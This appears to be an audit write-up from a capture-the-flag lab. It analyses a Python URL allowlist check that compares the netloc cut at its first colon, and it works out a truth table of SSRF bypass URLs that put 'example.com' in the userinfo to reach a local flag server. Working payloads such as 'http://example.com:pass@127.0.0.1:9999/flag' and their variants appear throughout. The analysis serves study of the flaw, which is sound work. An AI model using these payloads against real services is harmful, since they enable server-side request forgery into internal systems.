# Lane R1 — independent audit (recomputed from source)

Everything below was derived from `kit/browser-use-old/server.py` alone, then verified with
python3 stdlib. Run on both Python 3.15.0 and Python 3.11.15 (3.11 = the Dockerfile base,
`python:3.11-slim-trixie`). Outputs were identical on both.

## 1. Hand derivation of `_is_url_allowed`

```python
if not cfg.allowed_domains: return True      # allowlist = ["example.com"], so this branch never fires
parsed_url = urlparse(url)
domain = parsed_url.netloc.lower()           # NETLOC, not hostname. Userinfo and port are still in it.
if url == 'about:blank': return True         # exact-string check only
if ':' in domain: domain = domain.split(':')[0]   # cuts at the FIRST colon in the whole netloc
return any(domain == a.lower() or domain.endswith('.' + a.lower()) for a in allowed)
```

Four consequences, in order of importance:

1. The string compared against the allowlist is the **whole netloc**, not `parsed.hostname`. Netloc
   includes `user:pass@` and the port.
2. The truncation point is the **first** colon anywhere in the netloc. In `user:pass@host:port` the
   first colon sits inside the userinfo, so the compared string is exactly `user`.
3. Therefore the check inspects the **userinfo field**, and the fetch inspects the **host field**.
   Nothing forces them to agree. That is the SSRF divergence.
4. `endswith('.' + allowed)` means any subdomain of example.com passes, and a bare `@host` form
   fails, because `example.com@127.0.0.1` has no leading colon and is compared in full.

So a URL passes when the text before its first colon (lowercased) equals `example.com` or ends with
`.example.com`, and it fetches whatever `parsed.hostname` / `parsed.port` say.

## 2. Truth table (built independently, stdlib only)

Script: `/tmp/r1_table.py` + `/tmp/r1_extra.py`. Columns: what the check returns, then what the
fetch path (`http.client.HTTPConnection(parsed.hostname, parsed.port or 80)`) would do.

| allowed | hostname | port | path | compared domain | url |
|---|---|---|---|---|---|
| False | 127.0.0.1 | 9999 | /flag | `127.0.0.1` | `http://127.0.0.1:9999/flag` |
| **True** | 127.0.0.1 | 9999 | /flag | `example.com` | `http://example.com:pass@127.0.0.1:9999/flag` |
| False | 127.0.0.1 | 9999 | /flag | `example.com@127.0.0.1` | `http://example.com@127.0.0.1:9999/flag` |
| True | 127.0.0.1 | None | /flag | `example.com` | `http://example.com:9999@127.0.0.1/flag` |
| False | 127.0.0.1 | None | /flag | `example.com.` | `http://example.com.:9999@127.0.0.1/flag` |
| True | localhost | 9999 | /flag | `example.com` | `http://example.com:pass@localhost:9999/flag` |
| False | 127.0.0.1 | 9999 | /flag | `evil-example.com` | `http://evil-example.com:1@127.0.0.1:9999/flag` |

PASS/FAIL per claim:
- `127.0.0.1` negative control: FAIL to pass the check (403). Correct, as expected.
- `example.com:pass@127.0.0.1:9999`: PASSES the check and resolves to host 127.0.0.1 port 9999.
  **This is the winner.**
- `example.com@127.0.0.1:9999`: does not pass. The netloc has a colon (the port one), so it is cut
  to `example.com@127.0.0.1`, which is neither equal to nor a dot-suffix of `example.com`.
- `example.com:9999@127.0.0.1`: passes but port is None, so it fetches 127.0.0.1:80. Not the flag.
- `example.com.:9999@127.0.0.1`: does not pass. `example.com.` is not `example.com` and does not
  end with `.example.com` (the dot is on the wrong side).
- `example.com:pass@localhost:9999`: passes, and localhost reaches the flag server.
- `evil-example.com:1@127.0.0.1:9999`: does not pass. `-example.com` is not a `.example.com` suffix.

Extra rows worth knowing (same script):
- `http://sub.example.com:pass@127.0.0.1:9999/flag` -> allowed (dot-suffix), host 127.0.0.1, port 9999. Also wins.
- `http://example.com:pass@127.0.0.1.:9999/flag` -> allowed, host `127.0.0.1.`, port 9999. Works only because getaddrinfo accepts the trailing dot.
- `http://example.com:pass@127.0.0.1:9999` (no path) -> allowed, path empty, fetch uses `/`. FlagServer serves the flag on any path, so it also wins.

## 3. Runtime check of the fetch path

No reason for the winner to fail. Verified by monkeypatching `conn.send` and capturing the bytes
`http.client` would put on the wire:

```
http://example.com:pass@127.0.0.1:9999/flag
  host='127.0.0.1' port=9999 path='/flag'
  wire: b'GET /flag HTTP/1.1\r\nHost: 127.0.0.1:9999\r\nAccept-Encoding: identity\r\n\r\n'
```

- **Userinfo never reaches the socket.** `urlparse` puts `example.com:pass` in `.username`/`.password`
  and hands `HTTPConnection` the bare host `127.0.0.1`. The colon inside the password is harmless;
  splitting is on the last `@`, unchanged since Python 3.6 and identical on 3.11 and 3.15.
- **Port.** `.port` is `9999`, an int, so `parsed.port or 80` is 9999 and no ValueError is possible.
  (A non-numeric port such as `127.0.0.1:abc` passes the check but raises ValueError inside the
  `try`, giving 502.)
- **Path.** `/flag` is passed through untouched. Query and fragment are dropped, which is fine here.
- **Host header.** `127.0.0.1:9999`, no userinfo, and `FlagServer` ignores Host anyway.
- **Server side.** `FlagServer` binds `127.0.0.1:9999`, opens `FLAG_FILE` per request, and answers
  200 with the flag for every GET path. `Runner` returns the body to the client unchanged.
- Only soft risk: `localhost` resolves `::1` first (this Mac and Debian's /etc/hosts both list it),
  `create_connection` tries `::1`, gets refused, then falls through to `127.0.0.1`. It works but
  costs one failed connect. Prefer the literal `127.0.0.1`.

## 4. Payloads that pass the check but do NOT reach 127.0.0.1:9999/flag

- `http://example.com:9999@127.0.0.1/flag` — passes, but port is None so it goes to port 80. This is
  the trap: putting the port inside the userinfo loses the port.
- `http://example.com:pass@127.0.0.1/flag` — same trap, port None, port 80.
- `http://example.com:pass@127.0.0.1:9999@evil/flag` — passes; userinfo swallows everything up to
  the last `@`, so the real host is `evil`, port 80. Fetches the wrong host entirely.
- `http://example.com:pass@127.0.0.1:abc/flag` — passes the filter, dies with ValueError in
  `.port`, returns 502.
- `http://example.com/flag` — passes, fetches the real example.com on port 80. No SSRF.
- `http://example.com:pass@[::1]:9999/flag` — passes and host is `::1`. Reaches the flag only if the
  server listened on IPv6; it binds `127.0.0.1` only, so this is a 502.
- `http://example.com.:9999@127.0.0.1/flag` — a near miss, but it is rejected by the filter, not a
  false positive.

## Verdict

**Winner: `http://example.com:pass@127.0.0.1:9999/flag`.**

The filter compares the netloc truncated at its first colon, which lands inside the userinfo, so
`example.com` satisfies the allowlist while `urlparse`'s `.hostname`/`.port` send the request to
`127.0.0.1:9999`. The fetch path adds no failure mode: userinfo is stripped before the socket, the
port is a valid int, the path is forwarded verbatim, and the Host header is irrelevant to
FlagServer. Equivalent working variants: `sub.example.com:pass@127.0.0.1:9999/flag` and
`example.com:pass@localhost:9999/flag`.
